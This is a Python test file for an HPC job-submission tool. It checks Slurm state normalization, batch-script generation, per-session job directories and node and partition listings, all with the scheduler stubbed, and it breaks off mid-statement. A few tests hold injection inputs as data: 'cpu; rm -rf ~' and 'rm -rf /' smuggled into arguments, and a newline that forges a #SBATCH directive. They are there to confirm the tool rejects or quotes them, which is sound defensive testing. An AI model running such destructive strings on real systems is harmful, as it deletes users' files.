"""HPC batch submission (``cluster_submit``) and normalized job status
(``cluster_job_status``). ``_run_bash`` is stubbed; no scheduler is touched.
"""

import json
import os
import shlex
import shutil
import subprocess
import tempfile
import unittest
import unittest.mock
from unittest.mock import patch
from pathlib import Path

_SERVERS = Path(__file__).resolve().parents[1] / "servers"

from mimir.shared.cluster import commands as cluster_commands
from mimir.servers.hpc import server_hpc
from mimir.tests.support.stubs import stub_attr
from mimir.servers.hpc import node_profiles as hpc_node_profiles
from mimir.servers.hpc import jobs as hpc_jobs
from mimir.servers.hpc import cli as hpc_cli
from mimir.servers.hpc import cluster_reads
from mimir.shared import shell_activity
from mimir.shared.cluster import site as cluster_site
from mimir.shared.cluster import shared_roots
from mimir.shared.cluster import ssh_mux
from mimir.shared.cluster.schedulers import UNKNOWN_JOB, JobState
from mimir.shared.jobs import SLURM_JOB_ID

from mimir.tests.support.scheduler import local_slurm, reads_through_stubs


def _canned(mapping: dict):
    """Return a fake _run_bash whose output depends on the command substring.

    Records every call as ``fake.calls`` — ``(script, stdin, host)`` — because what a
    tool submits, how it submits it, and which scheduler it went to are three things
    worth asserting on, and only this sees them.
    """
    def fake(script: str, timeout: int, stdin: str | None = None, *,
             host: str = "") -> dict:
        fake.calls.append((script, stdin, host))
        for key, (status, out) in mapping.items():
            if key in script:
                return {"status": status, "stdout": out, "stderr": "",
                        "returncode": 0 if status == "ok" else 1}
        return {"status": "ok", "stdout": "", "stderr": "", "returncode": 0}
    fake.calls: list = []
    return fake


class NormalizedStateTests(unittest.TestCase):
    """Slurm's words read into run words, on this machine's Slurm whatever the host has."""

    def setUp(self) -> None:
        local_slurm(self)

    def _state(self, mapping: dict) -> str:
        stub_attr(self, cluster_commands, "run_bash", _canned(mapping))
        return hpc_jobs.normalized_job_state("123")[0]

    def test_running_and_pending_from_squeue(self) -> None:
        self.assertEqual(self._state({"squeue": ("ok", "RUNNING")}), "running")
        self.assertEqual(self._state({"squeue": ("ok", "PENDING")}), "pending")

    def test_a_job_the_queue_calls_finished_is_finished(self) -> None:
        """Following it further is following something that cannot change again.

        A watcher drops a run the moment its state is terminal, so recognising the
        state *is* the cleanup: until these were read as terminal, a cancelled job was
        polled for as long as the process lived.
        """
        for state, expected in (("COMPLETED", "done"),
                                ("FAILED", "crashed"),
                                ("CANCELLED", "crashed"),
                                ("CANCELLED BY 1234", "crashed"),
                                ("TIMEOUT", "crashed"),
                                ("OUT_OF_MEMORY", "crashed"),
                                ("NODE_FAIL", "crashed")):
            with self.subTest(state=state):
                self.assertEqual(self._state({"squeue": ("ok", state)}), expected)

    def test_a_site_with_no_accounting_still_settles_its_jobs(self) -> None:
        """The case this exists for.

        Not every cluster runs Slurm accounting, so there is no second answer to settle
        a job with — and a state the queue reports but this client did not classify used
        to fall through to "in the queue, so still running".
        """
        state = self._state({"squeue": ("ok", "CANCELLED"), "sacct": ("error", "")})
        self.assertEqual(state, "crashed")

    def test_the_queue_is_believed_without_asking_accounting_at_all(self) -> None:
        """One round trip rather than two, for every finished job."""
        fake = _canned({"squeue": ("ok", "COMPLETED")})
        stub_attr(self, cluster_commands, "run_bash", fake)
        hpc_jobs.normalized_job_state("123")
        self.assertEqual([c[0].split()[0] for c in fake.calls], ["squeue"])

    def test_an_array_with_one_task_cancelled_is_not_an_array_that_completed(self) -> None:
        self.assertEqual(
            self._state({"squeue": ("ok", "COMPLETED\nCANCELLED\nCOMPLETED")}),
            "crashed")

    def test_a_finished_task_beside_a_running_one_keeps_the_job_live(self) -> None:
        self.assertEqual(
            self._state({"squeue": ("ok", "COMPLETED\nRUNNING")}), "running")

    def test_done_from_sacct_when_out_of_queue(self) -> None:
        self.assertEqual(
            self._state({"squeue": ("ok", ""), "sacct": ("ok", "COMPLETED")}), "done")

    def test_crashed_from_sacct(self) -> None:
        self.assertEqual(
            self._state({"squeue": ("ok", ""), "sacct": ("ok", "FAILED")}), "crashed")
        self.assertEqual(
            self._state({"squeue": ("ok", ""), "sacct": ("ok", "TIMEOUT")}), "crashed")

    def test_unknown_when_nowhere(self) -> None:
        self.assertEqual(
            self._state({"squeue": ("ok", ""), "sacct": ("ok", "")}), "unknown")

    def test_a_running_job_says_its_partition_and_its_nodes(self) -> None:
        stub_attr(self, cluster_commands, "run_bash",
                  _canned({"squeue": ("ok", "RUNNING|gpu[007-008]|gpu_a100")}))
        found = hpc_jobs.normalized_job_state("123")
        self.assertEqual(found.state, "running")
        self.assertEqual(found.nodes, ["gpu007", "gpu008"])
        self.assertEqual(found.partitions, ["gpu_a100"])

    def test_a_queued_job_lists_every_partition_it_may_start_on(self) -> None:
        """Submitted to several, it waits on all of them until one takes it."""
        stub_attr(self, cluster_commands, "run_bash",
                  _canned({"squeue": ("ok", "PENDING|(Priority)|cpu,cpu_long")}))
        found = hpc_jobs.normalized_job_state("123")
        self.assertEqual((found.state, found.nodes, found.partitions),
                         ("pending", [], ["cpu", "cpu_long"]))

    def test_a_finished_job_is_on_no_partition(self) -> None:
        stub_attr(self, cluster_commands, "run_bash",
                  _canned({"squeue": ("ok", "COMPLETED|node1|cpu")}))
        self.assertEqual(hpc_jobs.normalized_job_state("123").partitions, [])


class SlurmJobStatusToolTests(unittest.TestCase):
    def setUp(self) -> None:
        local_slurm(self)


    def test_returns_normalized_state(self) -> None:
        stub_attr(self, cluster_commands, "run_bash", _canned({"squeue": ("ok", "RUNNING")}))
        res = server_hpc.cluster_job_status(job_id="7")
        self.assertEqual(res["status"], "ok")
        self.assertEqual(res["state"], "running")
        self.assertEqual(res["job_id"], "7")

    def test_empty_job_id_errors(self) -> None:
        self.assertEqual(server_hpc.cluster_job_status(job_id="").get("status"), "error")

    def test_the_status_says_where_the_job_runs(self) -> None:
        """What the watcher keeps and the panel's badge says: partition and nodes."""
        stub_attr(self, cluster_commands, "run_bash",
                  _canned({"squeue": ("ok", "RUNNING|gpu007|gpu_a100")}))
        res = server_hpc.cluster_job_status(job_id="7")
        self.assertEqual(res["partitions"], ["gpu_a100"])
        self.assertEqual(res["nodes"], ["gpu007"])


class SbatchSubmitTests(unittest.TestCase):
    def setUp(self) -> None:
        # Job dirs land under the submitting session's state dir; point the state dir at
        # a temp tree. Through the environment, so the test exercises the real
        # resolution (state_paths.session_state_dir) rather than a patched constant.
        # What else of the user's is running is asked through the shared seam, not
        # through this module's _run_bash — so it is stubbed separately or every case
        # here shells out to a real scheduler and waits out its timeout.
        stub_attr(self, hpc_jobs, "submitted_here_by_host", lambda *_a, **_k: {"": []})
        # One scheduler, this machine's own, so resolution has nothing to refuse and
        # the real cluster_site.resolve_host is what runs. Forced rather than mocked: the
        # probe is a fact about the developer's machine, which a test may not inherit.
        local_slurm(self)
        # Everything a submission runs goes through _run_bash now — the submit itself
        # (the script on sbatch's stdin) and the question of what else of the user's is
        # running unaccounted for. Stubbed for the whole class: unstubbed, every case
        # shells out to a real scheduler through a login shell and waits out its
        # timeout. The piped scripts are kept, since what was submitted is the thing
        # several cases are about.
        self.piped: list[str] = []

        def _fake_bash(script, timeout, stdin=None, *, host=""):
            self.piped.append(stdin or "")
            if "sbatch" in script:
                return {"status": "ok", "stdout": "Submitted batch job 4242",
                        "stderr": "", "returncode": 0}
            return {"status": "ok", "stdout": "", "stderr": "", "returncode": 0}

        stub_attr(self, cluster_commands, "run_bash", _fake_bash)
        self._tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self._tmp.cleanup)
        self._state = os.path.join(self._tmp.name, "state")
        os.makedirs(self._state)
        env = patch.dict(os.environ, {"MIMIR_STATE_DIR": self._state}, clear=False)
        env.start()
        self.addCleanup(env.stop)
        os.environ.pop("MIMIR_SESSION_ID", None)
        os.environ.pop("MIMIR_HPC_JOBS_DIR", None)


    def _submit(self, **kwargs) -> dict:
        return server_hpc.cluster_submit(
            command=kwargs.pop("command", "echo hi"),
            partition=kwargs.pop("partition", "cpu"),
            confirm=True, **kwargs)

    def test_two_submissions_in_the_same_second_get_two_directories(self) -> None:
        """The stamp resolves to the second, and exist_ok=True shared the directory.

        Two sessions submitting at the same moment overwrote each other's
        batch_script.sh, slurm.log and slurm_job_id.
        """
        first = self._submit()["job_dir"]
        second = self._submit()["job_dir"]
        self.assertNotEqual(first, second)
        self.assertTrue(os.path.isfile(os.path.join(first, "batch_script.sh")))
        self.assertTrue(os.path.isfile(os.path.join(second, "batch_script.sh")))

    def test_each_session_submits_into_its_own_directory(self) -> None:
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            mine = self._submit()["job_dir"]
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-b"}):
            theirs = self._submit()["job_dir"]
        self.assertIn(os.path.join("sessions", "session-a", "hpc_jobs"), mine)
        self.assertIn(os.path.join("sessions", "session-b", "hpc_jobs"), theirs)

    def test_a_job_submitted_elsewhere_is_still_findable_and_says_so(self) -> None:
        """A Slurm job outlives its conversation; filing it per session must not hide it."""
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            submitted = self._submit()["job_dir"]
        stub_attr(self, hpc_jobs, "normalized_job_state", lambda jid, *, host="": JobState("running", "RUNNING", ["gpu007"]))
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-b"}):
            status = server_hpc.cluster_job_status(job_id="4242")
        self.assertEqual(status["job_dir"], submitted)
        self.assertEqual(status["submitted_by_another_session"], "session-a")

    def test_a_job_of_this_session_is_not_labelled_as_another_s(self) -> None:
        stub_attr(self, hpc_jobs, "normalized_job_state", lambda jid, *, host="": JobState("running", "RUNNING", ["gpu007"]))
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            submitted = self._submit()["job_dir"]
            status = server_hpc.cluster_job_status(job_id="4242")
        self.assertEqual(status["job_dir"], submitted)
        self.assertNotIn("submitted_by_another_session", status)

    def _status_as(self, state: str, job_id: str = "4242") -> dict:
        stub_attr(self, hpc_jobs, "normalized_job_state", lambda jid, *, host="": JobState(state, state.upper(),
                                     ["gpu007"] if state == "running" else []))
        return server_hpc.cluster_job_status(job_id=job_id)

    def test_a_terminal_poll_settles_the_submission_directory(self) -> None:
        """The counterpart of a shell job's exit-code trap.

        A submission records an id, and an id never stops existing — so whoever asks
        later whether this workspace still has work running reads the directory as live
        for ever. This poll is the only thing that will ever know otherwise.
        """
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            job_dir = self._submit()["job_dir"]
            self._status_as("done")
        with open(os.path.join(job_dir, "slurm_state")) as fh:
            self.assertEqual(fh.read().strip(), "done")

    def test_a_job_still_in_the_queue_is_not_settled(self) -> None:
        for state in ("running", "pending"):
            with self.subTest(state=state), \
                 patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
                job_dir = self._submit()["job_dir"]
                self._status_as(state)
                self.assertFalse(os.path.exists(os.path.join(job_dir, "slurm_state")))

    def test_a_job_slurm_has_forgotten_is_settled_as_unknown(self) -> None:
        # Terminal and claiming nothing. Leaving it blank would read as "still running"
        # for ever, which is the failure this whole record exists to end.
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            job_dir = self._submit()["job_dir"]
            self._status_as("unknown")
        with open(os.path.join(job_dir, "slurm_state")) as fh:
            self.assertEqual(fh.read().strip(), "unknown")

    def test_the_first_observation_stands(self) -> None:
        # sacct's retention window expires and the same job then reads 'unknown'.
        # Overwriting would turn every recorded outcome into "forgotten" given time.
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            job_dir = self._submit()["job_dir"]
            self._status_as("crashed")
            stub_attr(self, hpc_jobs, "normalized_job_state", lambda jid, *, host="": UNKNOWN_JOB)
            server_hpc.cluster_job_status(job_id="4242")
        with open(os.path.join(job_dir, "slurm_state")) as fh:
            self.assertEqual(fh.read().strip(), "crashed")

    def test_another_session_s_poll_settles_it_too(self) -> None:
        # The record belongs to the job, not to whoever looked — and the reader that
        # needs it most is scanning sessions that may have no agent at all.
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            job_dir = self._submit()["job_dir"]
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-b"}):
            self._status_as("done")
        self.assertTrue(os.path.exists(os.path.join(job_dir, "slurm_state")))

    def test_an_unwritable_directory_does_not_cost_the_answer(self) -> None:
        with patch.dict(os.environ, {"MIMIR_SESSION_ID": "session-a"}):
            job_dir = self._submit()["job_dir"]
            os.chmod(job_dir, 0o500)
            self.addCleanup(os.chmod, job_dir, 0o700)
            status = self._status_as("done")
        self.assertEqual(status["state"], "done")

    def test_requires_confirm(self) -> None:
        res = server_hpc.cluster_submit(command="echo hi", partition="cpu")
        self.assertEqual(res.get("status"), "error")
        self.assertIn("confirm", res.get("hint", ""))

    def test_submits_and_returns_descriptor(self) -> None:
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': {
            "status": "ok", "stdout": "Submitted batch job 4242",
            "stderr": "", "returncode": 0})
        res = server_hpc.cluster_submit(command="echo hi", partition="cpu", confirm=True)
        self.assertEqual(res.get("status"), "ok")
        self.assertEqual(res["job_id"], "4242")
        job = res["background_job"]
        self.assertEqual(job["server"], "hpc")
        self.assertEqual(job["job_key"], "4242")
        self.assertEqual(job["status_op"]["tool"], "cluster_job_status")
        self.assertEqual(job["status_op"]["args"]["job_id"], "4242")
        self.assertTrue(os.path.isfile(res["batch_script"]))
        with open(res["batch_script"]) as fh:
            script = fh.read()
        self.assertIn("#SBATCH --partition=cpu", script)
        self.assertIn("echo hi", script)

    def test_a_job_asking_gpus_checks_it_holds_them_before_the_command(self) -> None:
        with open(self._submit(command="./solver", gpus=2)["batch_script"]) as fh:
            script = fh.read()
        self.assertIn("#SBATCH --gres=gpu:2", script)
        self.assertLess(script.index("2 GPU(s) asked"), script.index("./solver"))
        with open(self._submit(command="./solver")["batch_script"]) as fh:
            self.assertNotIn("gpu preflight", fh.read())

    def test_a_request_the_partition_disagrees_with_is_noted_never_refused(self) -> None:
        types = [{"partitions": ["accel"], "gres": "gpu:a100:4"}, {"partitions": ["cpu"], "gres": ""}]
        stub_digest(self, node_types=types)
        self.assertIn("4× a100", self._submit(partition="accel")["gpu_note"])
        self.assertIn("describes no GPU on 'cpu'", self._submit(partition="cpu", gpus=1)["gpu_note"])
        for agreed in ({"partition": "accel", "gpus": 1}, {"partition": "cpu"}, {"partition": "elsewhere", "gpus": 1}):
            self.assertNotIn("gpu_note", self._submit(**agreed))
        stub_digest(self, node_types=types, degraded="no architecture")
        self.assertNotIn("gpu_note", self._submit(partition="cpu", gpus=1))

    def test_a_command_naming_what_the_nodes_lack_is_not_submitted(self) -> None:
        data = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, data, True)
        script = os.path.join(data, "run.py")
        with open(script, "w") as fh:
            fh.write("pass\n")
        seen: dict[str, str] = {}
        stub_attr(self, shared_roots, "node_view", lambda host, partition, path: next(
            (state for root, state in seen.items() if path.startswith(root)), None))
        with patch.dict(os.environ, {"TMPDIR": data}):
            self.assertIn(script, self._submit(command=f"python {script}")["node_view"])
            seen[data] = "no"
            refused = self._submit(command=f"python {script}")
        self.assertEqual(refused["status"], "error")
        self.assertIn("would not find it", refused["error"])

    def test_unparseable_sbatch_output_errors(self) -> None:
        stub_attr(self, cluster_commands, "run_bash", lambda script, t, stdin=None, host='': {
            "status": "ok", "stdout": "no id here", "stderr": "", "returncode": 0})
        res = server_hpc.cluster_submit(command="x", partition="cpu", confirm=True)
        self.assertEqual(res.get("status"), "error")
        self.assertIn("job id", res.get("error", ""))

    def test_invalid_walltime_rejected(self) -> None:
        res = server_hpc.cluster_submit(command="x", partition="cpu",
                                       wall_time="notatime", confirm=True)
        self.assertEqual(res.get("status"), "error")

    def test_comment_lands_in_the_script_quoted(self) -> None:
        """Free text with spaces still has to be one --comment value to Slurm."""
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': {
            "status": "ok", "stdout": "Submitted batch job 7", "stderr": "",
            "returncode": 0})
        res = server_hpc.cluster_submit(command="echo hi", partition="cpu",
                                       comment="mimir ratchet iter 12", confirm=True)
        self.assertEqual(res.get("status"), "ok", msg=res)
        self.assertEqual(res["comment"], "mimir ratchet iter 12")
        with open(res["batch_script"]) as fh:
            self.assertIn("#SBATCH --comment='mimir ratchet iter 12'", fh.read())

    def test_without_a_comment_the_directive_is_absent(self) -> None:
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': {
            "status": "ok", "stdout": "Submitted batch job 8", "stderr": "",
            "returncode": 0})
        res = server_hpc.cluster_submit(command="echo hi", partition="cpu", confirm=True)
        with open(res["batch_script"]) as fh:
            self.assertNotIn("--comment", fh.read())

    def test_a_newline_in_the_comment_is_refused_before_slurm(self) -> None:
        """It would otherwise forge a #SBATCH directive line of its own."""
        called: list = []
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': called.append(argv) or {
            "status": "ok", "stdout": "Submitted batch job 9", "stderr": "",
            "returncode": 0})
        res = server_hpc.cluster_submit(
            command="echo hi", partition="cpu", confirm=True,
            comment="baseline\n#SBATCH --partition=everything")
        self.assertEqual(res.get("status"), "error", msg=res)
        self.assertEqual(called, [])


class ClusterAllocateTests(unittest.TestCase):
    """``cluster_allocate`` takes resources as arguments and validates them on the path that
    executes.
    """

    def setUp(self) -> None:
        local_slurm(self)
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': {
            "status": "ok", "stdout": "salloc: Granted job allocation 77",
            "stderr": "", "returncode": 0})


    def test_unconfirmed_returns_the_exact_command_as_preview(self) -> None:
        res = server_hpc.cluster_allocate(partition="cpu", nodes=2, mem="8G")
        self.assertEqual(res.get("status"), "error")
        self.assertIn("--partition=cpu", res["command"])
        self.assertIn("--nodes=2", res["command"])
        self.assertIn("--mem=8G", res["command"])

    def test_invalid_time_and_mem_are_rejected_on_the_executing_path(self) -> None:
        for kwargs in ({"time": "notatime"}, {"mem": "lots"}):
            res = server_hpc.cluster_allocate(partition="cpu", confirm=True, **kwargs)
            self.assertEqual(res.get("status"), "error", kwargs)

    def test_partition_is_required(self) -> None:
        res = server_hpc.cluster_allocate(partition="", confirm=True)
        self.assertEqual(res.get("status"), "error")

    def test_shell_metacharacters_stay_one_argv_token(self) -> None:
        # No shell is involved, so a metacharacter is just a bad partition name.
        res = server_hpc.cluster_allocate(partition="cpu; rm -rf ~", confirm=True)
        self.assertEqual(res.get("status"), "ok")
        self.assertIn("'--partition=cpu; rm -rf ~'", res["command"])

    def test_comment_is_one_argv_token_and_validated(self) -> None:
        accepted = server_hpc.cluster_allocate(partition="cpu", comment="debug session",
                                            confirm=True)
        self.assertEqual(accepted.get("status"), "ok", msg=accepted)
        self.assertIn("'--comment=debug session'", accepted["command"])
        rejected = server_hpc.cluster_allocate(partition="cpu", comment="a\nb", confirm=True)
        self.assertEqual(rejected.get("status"), "error")

    def test_extra_args_takes_flags_only(self) -> None:
        rejected = server_hpc.cluster_allocate(partition="cpu", extra_args="--x=1 rm -rf /", confirm=True)
        self.assertEqual(rejected.get("status"), "error")
        accepted = server_hpc.cluster_allocate(partition="cpu", extra_args="--exclusive", confirm=True)
        self.assertEqual(accepted.get("status"), "ok")
        self.assertIn("--exclusive", accepted["command"])


_SCONTROL = (
    "NodeName=gpu-n01 Arch=aarch64 CoresPerSocket=72 CPUAlloc=8 CPUEfctv=72 CPUTot=72 "
    "CPULoad=1.19 AvailableFeatures=gpu-node Gres=gpu:gh200:1(S:0) RealMemory=579000 "
    "AllocMem=4000 FreeMem=446444 Sockets=1 State=MIXED ThreadsPerCore=1 Partitions=gpu,gpu_night\n"
    "NodeName=cpu-n01 Arch=x86_64 CoresPerSocket=32 CPUAlloc=0 CPUEfctv=64 CPUTot=64 "
    "CPULoad=0.00 AvailableFeatures=(null) Gres=(null) RealMemory=773500 AllocMem=0 "
    "FreeMem=760000 Sockets=2 State=IDLE ThreadsPerCore=1 Partitions=cpu\n"
    "NodeName=cpu-n02 Arch=x86_64 CoresPerSocket=32 CPUAlloc=0 CPUEfctv=64 CPUTot=64 "
    "CPULoad=0.00 AvailableFeatures=(null) Gres=(null) RealMemory=773500 AllocMem=0 "
    "FreeMem=759000 Sockets=2 State=IDLE ThreadsPerCore=1 Partitions=cpu\n"
)


def _digest(partitions=None, left_out=None, private_jobs=None, node_types=None, degraded="") -> dict:
    """A scheduler's digest as the access rule reads it: usable partitions, what was left out."""
    return {"source": "scontrol", "degraded": degraded, "node_types": node_types or [], "signature": "",
            "partitions": [{"partition": p} for p in (partitions or [])],
            "left_out": {"nodes": 0, "partitions": left_out or {}},
            "private_jobs": private_jobs}


def stub_digest(case: unittest.TestCase, **kwargs) -> None:
    """Answer the tools' access rule from a canned digest, with no scheduler asked."""
    stub_attr(case, cluster_reads, "cached_cluster_digest", lambda host: _digest(**kwargs))


class ClusterNodesTests(unittest.TestCase):
    """Node inventory read from Slurm's own database — no allocation, so it can be
    consulted *before* choosing where to submit. Architecture is the field that earns
    the tool: on a mixed cluster a binary built on the login node does not run on an
    aarch64 compute node, and nothing else in the toolkit reports that."""

    def setUp(self) -> None:
        reads_through_stubs(self)
        local_slurm(self)
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': {
            "status": "ok", "stdout": _SCONTROL, "stderr": "", "returncode": 0})
        stub_digest(self)

    def test_only_the_partitions_the_user_can_submit_to_are_described(self) -> None:
        stub_digest(self, partitions=["cpu"], left_out={"gpu": "root only"})
        res = server_hpc.cluster_nodes()
        self.assertEqual(res["nodes_total"], 2)
        self.assertEqual(res["left_out"]["outside_your_partitions"], 1)
        self.assertEqual(res["left_out"]["partitions"], {"gpu": "root only"})
        refused = server_hpc.cluster_nodes(partition="gpu")
        self.assertEqual(refused["count"], 0)
        self.assertIn("root only", refused["note"])
        self.assertEqual(server_hpc.cluster_nodes(all_nodes=True)["nodes_total"], 3)
        self.assertEqual(server_hpc.cluster_nodes(node="gpu-n01")["count"], 1)

    def test_a_node_out_of_service_is_counted_not_offered(self) -> None:
        drained = _SCONTROL.replace("State=MIXED", "State=MIXED+DRAIN")
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': {
            "status": "ok", "stdout": drained, "stderr": "", "returncode": 0})
        res = server_hpc.cluster_nodes()
        self.assertEqual(res["nodes_total"], 2)
        self.assertEqual(res["left_out"]["out_of_service"], 1)
        # Asked for by state, it is there.
        self.assertEqual(server_hpc.cluster_nodes(states="drain")["nodes_total"], 1)


    def test_aggregates_nodes_onto_hardware_types(self) -> None:
        res = server_hpc.cluster_nodes()
        self.assertEqual(res["nodes_total"], 3)
        self.assertEqual(res["type_count"], 2)
        self.assertEqual(res["architectures"], ["aarch64", "x86_64"])
        # Most immediately usable first: the two idle CPU nodes outrank the mixed GPU one.
        first = res["node_types"][0]
        self.assertEqual(first["arch"], "x86_64")
        self.assertEqual(first["nodes_total"], 2)
        self.assertEqual(first["by_state"], {"idle": 2})

    def test_reports_live_occupancy_and_gpu_type(self) -> None:
        node = server_hpc.cluster_nodes(node="gpu-n01")["nodes"][0]
        self.assertEqual(node["arch"], "aarch64")
        self.assertEqual(node["gres"], "gpu:gh200:1")   # socket affinity stripped
        self.assertEqual(node["cpus_allocated"], 8)
        self.assertEqual(node["cpus_free"], 64)
        self.assertEqual(node["mem_free_mb"], 446444)
        self.assertEqual(node["partitions"], ["gpu", "gpu_night"])
        self.assertEqual(node["features"], "gpu-node")

    def test_null_gres_and_features_become_empty(self) -> None:
        node = server_hpc.cluster_nodes(node="cpu-n01")["nodes"][0]
        self.assertEqual(node["gres"], "")
        self.assertEqual(node["features"], "")

    def test_filters_by_partition_and_state(self) -> None:
        self.assertEqual(server_hpc.cluster_nodes(partition="gpu")["nodes_total"], 1)
        self.assertEqual(server_hpc.cluster_nodes(states="idle")["nodes_total"], 2)
        self.assertEqual(server_hpc.cluster_nodes(partition="nope")["count"], 0)

    def test_falls_back_to_sinfo_without_scontrol(self) -> None:
        """A cluster that restricts scontrol still gets an answer — minus what only
        scontrol knows, and told so rather than defaulted."""
        stub_attr(self, cluster_commands, "run_argv", lambda argv, t, host='': {"status": "error", "stderr": "denied"})
        rows = "cpu-n01|cpu|idle|64|773500|760000|(null)|2|32|1\ncpu-n01|cpu_night|idle|64|773500|760000|(null)|2|32|1\n"
        orig_bash = cluster_commands.run_bash
        stub_attr(self, cluster_commands, "run_bash", lambda s, t, host='': {"status": "ok", "stdout": rows, "stderr": "", "returncode": 0})
        try:
            res = server_hpc.cluster_nodes()
            self.assertEqual(res["nodes_total"], 1)   # one node in two partitions, not two nodes
            self.assertEqual(res["architectures"], [])
            self.assertIn("architecture", res["degraded"])
        finally:
            stub_attr(self, cluster_commands, "run_bash", orig_bash)


class PartitionAndQueueAccessTests(unittest.TestCase):
    """The tools apply the drawer's rule, and say when squeue shows only the user's jobs."""

    def setUp(self) -> None:
        reads_through_stubs(self)
        local_slurm(self)
        stub_attr(self, cluster_commands, "run_bash", lambda cmd, t, stdin=None, host='': {
            "status": "ok", "returncode": 0, "stderr": "",
            "stdout": ("gpu|PENDING|8|1|gres/gpu:2|Resources\n"
                       "cpu|PENDING|4|1|N/A|Priority\n" if cmd.startswith("squeue -h -t")
                       else "1|me|RUNNING|1:00|2:00|1|n1|a\n" if cmd.startswith("squeue")
                       else "cpu*|up|1-00|4|idle|64|773500\n"
                            "gpu|up|1-00|1|mix|72|579000\n")})
        stub_attr(self, cluster_site, "recorded_jobs", lambda: set())

    def test_partitions_are_the_usable_ones_with_what_waits_on_them(self) -> None:
        stub_digest(self, partitions=["cpu"], left_out={"gpu": "not open to your accounts"})
        res = server_hpc.cluster_partitions()
        self.assertEqual([r["partition"] for r in res["partitions"]], ["cpu"])
        self.assertEqual(res["left_out"], {"gpu": "not open to your accounts"})
        self.assertEqual(list(res["queue"]), ["cpu"])
        self.assertEqual(res["queue"]["cpu"]["waiting_cpus"], 4)
        self.assertNotIn("note", res)
        self.assertEqual(server_hpc.cluster_partitions(all_partitions=True)["count"], 2)

    def test_a_site_hiding_other_users_jobs_is_said(self) -> None:
        stub_digest(self, partitions=["cpu", "gpu"], private_jobs=True)
        self.assertIn("PrivateData=jobs", server_hpc.cluster_partitions()["note"])
        self.assertIn("PrivateData=jobs",
                      server_hpc.cluster_queue(user_only=False)["note"])
        self.assertNotIn("note", server_hpc.cluster_queue())


class SbatchTargetingTests(unittest.TestCase):
    def setUp(self) -> None:
        # A submission runs everything through _run_bash — the script goes to sbatch's
        # stdin — so that is the seam to stub: left alone, each case shells out to a
        # real scheduler. The piped script is what these cases are about.
        stub_attr(self, hpc_jobs, "submitted_here_by_host", lambda *_a, **_k: {"": []})
        local_slurm(self)
        self.piped: list[str] = []

        def _fake_bash(script, timeout, stdin=None, *, host=""):
            self.piped.append(stdin or "")
            if "sbatch" in script:
                return {"status": "ok", "stdout": "Submitted batch job 7",
                        "stderr": "", "returncode": 0}
            return {"status": "ok", "stdout": "", "stderr": "", "returncode": 0}

        stub_attr(self, cluster_commands, "run_bash", _fake_bash)
        self._orig_dir = os.environ.get("MIMIR_STATE_DIR")
        self._tmp = tempfile.TemporaryDirectory()
        os.environ["MIMIR_STATE_DIR"] = self._tmp.name

    def tearDown(self) -> None:
        if self._orig_dir is None:
            os.environ.pop("MIMIR_STATE_DIR", None)
        else:
            os.environ["MIMIR_STATE_DIR"] = self._orig_dir
        self._tmp.cleanup()

    def test_constraint_nodelist_exclusive_reach_the_script(self) -> None:
        res = server_hpc.cluster_submit(command="./bench", partition="cpu", constraint="icelake",
                                       nodelist="n[01-02]", exclusive=True, ntasks=4,
                                       confirm=True)
        self.assertEqual(res.get("status"), "ok", res.get("error"))
        script = self.piped[0]
        for want in ("--constraint=icelake", "--nodelist=n[01-02]", "--exclusive", "--ntasks=4"):
            self.assertIn(want, script)
        self.assertNotIn("--nodes=", script)   # 0 = scheduler default
        # The log goes where the job runs, so the two directives name one directory.
        self.assertIn("--chdir=", script)

    def test_bad_constraint_rejected(self) -> None:
        res = server_hpc.cluster_submit(command="x", partition="cpu", constraint="a b",
                                       confirm=True)
        self.assertEqual(res.get("status"), "error")


def _fake_scontrol(stdout: str):
    """Stands in for ``_run_argv``, recording which scheduler each call went to.

    The host is a keyword on the real one and the calls that matter here pass it, so a
    fake that dropped it would let a tool asking the wrong cluster pass. Readable
    afterwards as ``fake.hosts``.
    """
    def fake(argv, t, *, host=""):
        fake.hosts.append(host)
        if argv[:2] == ["scontrol", "show"]:
            return {"status": "ok", "stdout": stdout, "stderr": "", "returncode": 0}
        if argv[:1] == ["sbatch"]:
            return {"status": "ok", "stdout": "Submitted batch job 900", "stderr": "",
                    "returncode": 0}
        return {"status": "error", "stdout": "", "stderr": "", "returncode": 1}
    fake.hosts: list[str] = []
    return fake


_NODE_LSCPU = ("Architecture: x86_64\nModel name: Intel(R) Xeon(R) Platinum 8358\n"
               "Socket(s): 2\nCore(s) per socket: 32\nThread(s) per core: 1\n"
               "L3 cache: 96 MiB (2 instances)\nFlags: avx2 fma avx512f avx512bw avx512vl\n")


class NodeProfileTests(unittest.TestCase):
    """Probing a compute node on the node, and reading the result back."""

    def setUp(self) -> None:
        reads_through_stubs(self)
        local_slurm(self)
        self._tmp = tempfile.TemporaryDirectory()
        # Taken before anything here is set, which is what lets tearDown put the
        # environment back: captured after, it would restore this test's own job dir
        # and every later test would file its submissions into one shared directory.
        self._env = dict(os.environ)
        self._jobs_dir = os.path.join(self._tmp.name, "jobs")
        os.environ["MIMIR_HPC_JOBS_DIR"] = self._jobs_dir
        stub_attr(self, hpc_node_profiles, "NODE_PROFILES_DIR", os.path.join(self._tmp.name, "profiles"))
        stub_attr(self, cluster_commands, "run_argv", _fake_scontrol(_SCONTROL))
        stub_attr(self, cluster_commands, "run_bash", _canned({
